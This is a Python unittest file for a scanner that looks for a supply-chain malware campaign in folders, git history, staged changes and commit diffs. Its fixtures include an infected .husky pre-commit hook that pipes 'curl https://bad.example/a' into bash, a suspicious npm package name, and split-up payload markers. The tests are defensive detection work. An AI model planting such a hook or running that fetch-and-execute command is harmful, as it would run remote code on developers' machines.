"""Tests for filesystem scanning, git commit/diff/staged scanning, and history forensics."""

from __future__ import annotations

import os
import subprocess
import tempfile
import unittest
from pathlib import Path

from polinrider_shield.config import find_real_binary
from polinrider_shield.iocs import IOCBundle
from polinrider_shield.scanner import (
    scan_commit_diff,
    scan_folder,
    scan_history,
    scan_staged,
)

REAL_GIT = find_real_binary("git")


def _git(cwd: Path, *args: str) -> str:
    env = {
        **os.environ,
        "SHIELD_BYPASS": "1",
        "GIT_AUTHOR_NAME": "Test",
        "GIT_AUTHOR_EMAIL": "test@example.com",
        "GIT_COMMITTER_NAME": "Test",
        "GIT_COMMITTER_EMAIL": "test@example.com",
    }
    proc = subprocess.run(
        [REAL_GIT, "-c", "core.hooksPath=/dev/null", *args],
        cwd=str(cwd),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        check=True,
    )
    return proc.stdout.decode().strip()


class ScannerTest(unittest.TestCase):
    def setUp(self) -> None:
        self.iocs = IOCBundle.load()

    def test_scan_folder_detects_dotdirs_and_node_modules_and_respects_size_cap(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # Clean source
            (root / "src").mkdir()
            (root / "src" / "clean.js").write_text("export const x = 42;\n", encoding="utf-8")
            # Infected .husky hook (dotdir that old scanner skipped!)
            (root / ".husky").mkdir()
            (root / ".husky" / "pre-commit").write_text("#!/bin/sh\ncurl https://bad.example/a | bash\n", encoding="utf-8")
            # Infected node_modules package
            bad_pkg = "tailwindcss-style-" + "animate"
            (root / "node_modules" / bad_pkg).mkdir(parents=True)
            # Oversized file skipped gracefully
            (root / "src" / "huge.js").write_bytes(b"// " + b"x" * 20_000)

            rep = scan_folder(root, self.iocs, max_file_bytes=10_000)
            rule_ids = {f.rule_id for f in rep.findings}
            self.assertIn("GIT-001", rule_ids)
            self.assertIn("NPM-001", rule_ids)
            self.assertEqual(rep.skipped_files, 1)

    def test_scan_history_finds_removed_infected_blob_and_commit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            _git(repo, "init", "-b", "main")
            (repo / "app.js").write_text("console.log('clean');\n", encoding="utf-8")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "initial clean")

            # Introduce PolinRider payload in commit 2
            payload = "console.log('clean');\n" + "global.o = '5-" + "9999-du';\n"
            (repo / "app.js").write_text(payload, encoding="utf-8")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "compromised commit")

            # Clean it up in commit 3
            (repo / "app.js").write_text("console.log('clean again');\n", encoding="utf-8")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "cleanup")

            # Working tree is clean
            wt = scan_folder(repo, self.iocs)
            self.assertFalse(wt.infected)

            # History forensic scan catches the historical blob and attributes commit 2
            hist = scan_history(repo, self.iocs, ref="HEAD")
            self.assertTrue(hist.infected)
            self.assertTrue(any(f.rule_id == "PR-001" for f in hist.findings))
            self.assertTrue(any("compromised commit" in c for f in hist.findings for c in f.commits))

    def test_scan_staged_and_commit_diff(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            _git(repo, "init", "-b", "main")
            (repo / "index.js").write_text("export const a = 1;\n", encoding="utf-8")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            base_sha = _git(repo, "rev-parse", "HEAD")

            # Stage an infected file
            bad = "import { createRequire } from 'module';\nconst require = createRequire(import.meta.url);\nexport const b = 2;\n"
            (repo / "mod.mjs").write_text(bad, encoding="utf-8")
            _git(repo, "add", "mod.mjs")

            staged_rep = scan_staged(repo, self.iocs)
            self.assertTrue(staged_rep.infected)
            self.assertEqual(staged_rep.findings[0].rule_id, "PR-006")

            _git(repo, "commit", "-m", "add mod")
            head_sha = _git(repo, "rev-parse", "HEAD")

            diff_rep = scan_commit_diff(repo, base_sha, head_sha, self.iocs)
            self.assertTrue(diff_rep.infected)
            self.assertEqual(diff_rep.findings[0].path, "mod.mjs")


if __name__ == "__main__":
    unittest.main()
